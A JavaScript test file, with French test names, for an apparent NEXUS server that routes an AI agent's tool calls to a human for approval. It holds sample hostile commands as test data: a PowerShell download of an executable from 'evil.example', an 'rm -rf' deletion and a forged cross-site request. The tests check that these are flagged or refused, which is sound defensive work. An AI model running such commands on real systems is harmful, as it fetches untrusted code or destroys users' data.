import assert from 'node:assert/strict';
import { ecrireFils, lireFils } from './aide-fils.mjs';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { after, before, describe, it } from 'node:test';

let tempRoot;
let dataDir;
let server;
let baseUrl;
let perms;
let threads;
let buildCommandSpec;

const LOCAL = { id: 'local', name: 'Ce PC', type: 'local', agents: ['agy', 'claude'] };
const SSH = { id: 'node-portable', name: 'Portable', type: 'ssh', sshAlias: 'portable', remoteOs: 'windows', defaultCwd: 'C:\\Users\\x\\NEXUS', agents: ['agy', 'claude'] };

async function apiJson(route, options = {}) {
  const res = await fetch(`${baseUrl}${route}`, { headers: { 'Content-Type': 'application/json' }, ...options });
  return { status: res.status, body: await res.json().catch(() => ({})) };
}

before(async () => {
  tempRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'nexus-perm-'));
  dataDir = path.join(tempRoot, 'data');
  await fs.mkdir(dataDir, { recursive: true });
  process.env.NEXUS_DATA_DIR = dataDir;
  await fs.writeFile(path.join(dataDir, 'nodes.json'), JSON.stringify([
    { ...LOCAL, remoteOs: 'windows', defaultCwd: '', lastCheck: null },
    { ...SSH, lastCheck: null },
  ]), 'utf8');
  await fs.writeFile(path.join(dataDir, 'projects.json'), JSON.stringify([
    { id: 'proj-verrou', name: 'Verrouillé', path: tempRoot, nodeId: 'local', tag: 'Projet', editPolicy: 'none' },
  ]), 'utf8');
  perms = await import('../server/permissions.mjs');
  threads = await import('../server/threads.mjs');
  ({ buildCommandSpec } = await import('../server/runner.mjs'));
  const { createNexusServer } = await import('../server/index.mjs');
  server = await createNexusServer();
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  baseUrl = `http://127.0.0.1:${server.address().port}`;
});

after(async () => {
  if (server) await new Promise((resolve) => server.close(resolve));
  if (tempRoot) await fs.rm(tempRoot, { recursive: true, force: true });
});

describe('Piste 1 : autorisations à la demande', () => {
  it('describeRequest : commande, sites reconnus ou non', () => {
    const ok = perms.describeRequest('Bash', { command: 'curl -L https://cdn.modrinth.com/data/x/mod.jar -o mods/mod.jar', description: 'Télécharger le mod' });
    assert.equal(ok.action, 'Lancer une commande');
    assert.deepEqual(ok.hosts, ['cdn.modrinth.com']);
    assert.deepEqual(ok.unknownHosts, []);
    const bad = perms.describeRequest('PowerShell', { command: 'iwr http://evil.example/x.exe -OutFile x.exe' });
    assert.deepEqual(bad.unknownHosts, ['evil.example']);
    assert.equal(perms.describeRequest('Write', { file_path: 'C:\\a.txt' }).detail, 'C:\\a.txt');
  });

  it('jeton inconnu refusé ; demande, attente, décision, fin d’exécution', async () => {
    assert.throws(() => perms.createPermissionRequest('faux', 'Bash', {}), (e) => e.statusCode === 403);
    const token = perms.registerPermissionRun({ runId: 'mission-test-1', label: 'Claude' });
    const { id } = perms.createPermissionRequest(token, 'Bash', { command: 'echo 1' });
    assert.ok(perms.hasPendingPermission('mission-test-1'));
    assert.equal(perms.listPendingPermissions().filter((r) => r.id === id).length, 1);
    await assert.rejects(perms.waitPermissionDecision(id, 'autre-jeton', 20), (e) => e.statusCode === 404);
    const pending = await perms.waitPermissionDecision(id, token, 20);
    assert.equal(pending.status, 'pending');
    const waiting = perms.waitPermissionDecision(id, token, 5000);
    perms.decidePermission(id, true);
    assert.equal((await waiting).status, 'allow');
    assert.throws(() => perms.decidePermission(id, false), (e) => e.statusCode === 409);
    assert.ok(!perms.hasPendingPermission('mission-test-1'));

    const second = perms.createPermissionRequest(token, 'Bash', { command: 'echo 2' });
    perms.unregisterPermissionRun(token);
    const res = await perms.waitPermissionDecision(second.id, token, 20);
    assert.equal(res.status, 'deny');
    assert.throws(() => perms.createPermissionRequest(token, 'Bash', {}), (e) => e.statusCode === 403);
  });

  it('refus : la raison est transmise à Claude', async () => {
    const token = perms.registerPermissionRun({ runId: 'mission-test-2' });
    const { id } = perms.createPermissionRequest(token, 'Bash', { command: 'rm -rf x' });
    perms.decidePermission(id, false, 'pas ce dossier');
    const res = await perms.waitPermissionDecision(id, token, 20);
    assert.equal(res.status, 'deny');
    assert.match(res.message, /pas ce dossier/);
    assert.deepEqual(perms.permissionToolResult('deny', {}, res.message).behavior, 'deny');
    assert.deepEqual(perms.permissionToolResult('allow', { command: 'x' }), { behavior: 'allow', updatedInput: { command: 'x' } });
    perms.unregisterPermissionRun(token);
  });

  it('buildCommandSpec : Claude de ce PC seulement, plan → default, option avant « -- »', () => {
    const spec = buildCommandSpec({ agent: 'claude', node: LOCAL, prompt: '--- question', mode: 'plan', askPermissions: true });
    assert.equal(spec.askPermissions, true);
    const i = spec.args.indexOf('--permission-mode');
    assert.equal(spec.args[i + 1], 'default');
    const t = spec.args.indexOf('--permission-prompt-tool');
    assert.equal(spec.args[t + 1], 'mcp__nexusperm__demander');
    assert.ok(t < spec.args.lastIndexOf('--'));
    assert.deepEqual(spec.args.slice(-2), ['--', '--- question']);
    assert.ok(!spec.args.includes('--dangerously-skip-permissions'));

    const edits = buildCommandSpec({ agent: 'claude', node: LOCAL, prompt: 'x', mode: 'accept-edits', askPermissions: true });
    assert.equal(edits.args[edits.args.indexOf('--permission-mode') + 1], 'acceptEdits');

    const plain = buildCommandSpec({ agent: 'claude', node: LOCAL, prompt: 'x', mode: 'plan' });
    assert.ok(!plain.args.includes('--permission-prompt-tool'));
    assert.equal(plain.args[plain.args.indexOf('--permission-mode') + 1], 'plan');

    const agy = buildCommandSpec({ agent: 'agy', node: LOCAL, prompt: 'x', mode: 'plan', askPermissions: true });
    assert.ok(!agy.askPermissions);
    assert.ok(!agy.args.includes('--permission-prompt-tool'));
    assert.ok(agy.warnings.some((w) => /Claude sur ce PC/.test(w)));
  });

  it('API : routes des demandes, jeton exigé, décision depuis la page', async () => {
    const refused = await apiJson('/api/permissions/request', { method: 'POST', body: JSON.stringify({ token: 'faux', tool_name: 'Bash', input: {} }) });
    assert.equal(refused.status, 403);
    const token = perms.registerPermissionRun({ runId: 'mission-test-3', label: 'Claude · essai' });
    const created = await apiJson('/api/permissions/request', { method: 'POST', body: JSON.stringify({ token, tool_name: 'Bash', input: { command: 'echo api' } }) });
    assert.equal(created.status, 201);
    const list = await apiJson('/api/permissions');
    const item = list.body.find((r) => r.id === created.body.id);
    assert.equal(item.detail, 'echo api');
    assert.ok(!('input' in item) && !('token' in item));
    const decided = await apiJson(`/api/permissions/${created.body.id}`, { method: 'POST', body: JSON.stringify({ allow: true }) });
    assert.equal(decided.status, 200);
    const waited = await apiJson(`/api/permissions/${created.body.id}/wait`, { method: 'POST', body: JSON.stringify({ token }) });
    assert.equal(waited.body.status, 'allow');
    // Décision venant d'un autre site : refusée par le verrou anti-sites tiers.
    const csrf = await apiJson(`/api/permissions/${created.body.id}`, { method: 'POST', headers: { 'Content-Type': 'application/json', Origin: 'http://evil.example' }, body: JSON.stringify({ allow: true }) });
    assert.equal(csrf.status, 403);
    perms.unregisterPermissionRun(token);
  });

  it('pont MCP réel : Claude demande, tu autorises dans NEXUS, le pont répond « allow »', async () => {
    const token = perms.registerPermissionRun({ runId: 'mission-test-4' });
    const bridge = spawn(process.execPath, [fileURLToPath(new URL('../server/permission-mcp.mjs', import.meta.url))], {
      env: { ...process.env, NEXUS_PERM_URL: baseUrl, NEXUS_PERM_TOKEN: token },
      stdio: ['pipe', 'pipe', 'inherit'],
    });
    const replies = new Map();
    let buf = '';
    bridge.stdout.on('data', (d) => {
      buf += d;
      let n;
      while ((n = buf.indexOf('\n')) >= 0) {
        const msg = JSON.parse(buf.slice(0, n));
        buf = buf.slice(n + 1);
        replies.get(msg.id)?.(msg);
      }
    });
    const call = (id, method, params) => new Promise((resolve) => {
      replies.set(id, resolve);
      bridge.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', id, method, params })}\n`);
    });
    try {
      const init = await call(1, 'initialize', { protocolVersion: '2025-06-18' });
      assert.equal(init.result.serverInfo.name, 'nexusperm');
      const tools = await call(2, 'tools/list', {});
      assert.equal(tools.result.tools[0].name, 'demander');
      const pending = call(3, 'tools/call', { name: 'demander', arguments: { tool_name: 'Bash', input: { command: 'echo pont' } } });
      let req;
      for (let i = 0; i < 50 && !req; i += 1) {
        await new Promise((r) => setTimeout(r, 50));
        req = perms.listPendingPermissions().find((r) => r.detail === 'echo pont');
      }
      assert.ok(req, 'la demande doit apparaître dans NEXUS');
      perms.decidePermission(req.id, true);
      const res = await pending;
      assert.deepEqual(JSON.parse(res.result.content[0].text), { behavior: 'allow', updatedInput: { command: 'echo pont' } });

      // Jeton retiré (fin d'exécution) : le pont refuse sans attendre.
      perms.unregisterPermissionRun(token);
      const after = await call(4, 'tools/call', { name: 'demander', arguments: { tool_name: 'Bash', input: { command: 'echo 2' } } });
      assert.equal(JSON.parse(after.result.content[0].text).behavior, 'deny');
    } finally {
      bridge.kill();
    }
  });

  it('fils : « demander mon accord » refusé pour Gemini, en échange auto et sur projet verrouillé', async () => {
    const base = {
      id: 'thread-1-bbbbbb', title: 'Essai', status: 'idle', createdAt: '2026-12-04T10:00:00.000Z', updatedAt: '2026-12-04T10:00:00.000Z',
      projectId: '', timeoutSec: 60, context: '', attachments: null,
      attachNames: { a: 'nexus-att-0123456789abcdef', b: 'nexus-att-fedcba9876543210' },
      participants: {
        a: { agent: 'agy', nodeId: 'local', nodeName: 'Ce PC', model: '', effort: 'low', cwd: '' },
        b: { agent: 'claude', nodeId: 'local', nodeName: 'Ce PC', model: '', effort: 'low', cwd: '' },
      },
      sessions: { a: { id: '', started: false }, b: { id: '11111111-2222-4333-8444-555555555555', started: false } },
      auto: { active: false, remaining: 0, used: 0 }, currentRunId: '', currentTarget: '', lastNote: '', messages: [],
    };
    await ecrireFils(dataDir, [base, { ...base, id: 'thread-2-cccccc', projectId: 'proj-verrou' }]);
    const turn = (id, body) => apiJson(`/api/threads/${id}/turn`, { method: 'POST', body: JSON.stringify({ text: 'Salut', ...body }) });
    assert.equal((await turn('thread-1-bbbbbb', { target: 'a', askPermissions: true })).status, 400);
    assert.equal((await turn('thread-1-bbbbbb', { target: 'b', askPermissions: true, autoTurns: 2 })).status, 400);
    assert.equal((await turn('thread-2-cccccc', { target: 'b', askPermissions: true })).status, 403);
    const saved = await lireFils(dataDir);
    assert.ok(saved.every((t) => t.status === 'idle' && t.messages.length === 0), 'aucun tour lancé ni message ajouté');
    assert.ok(threads);
  });
});
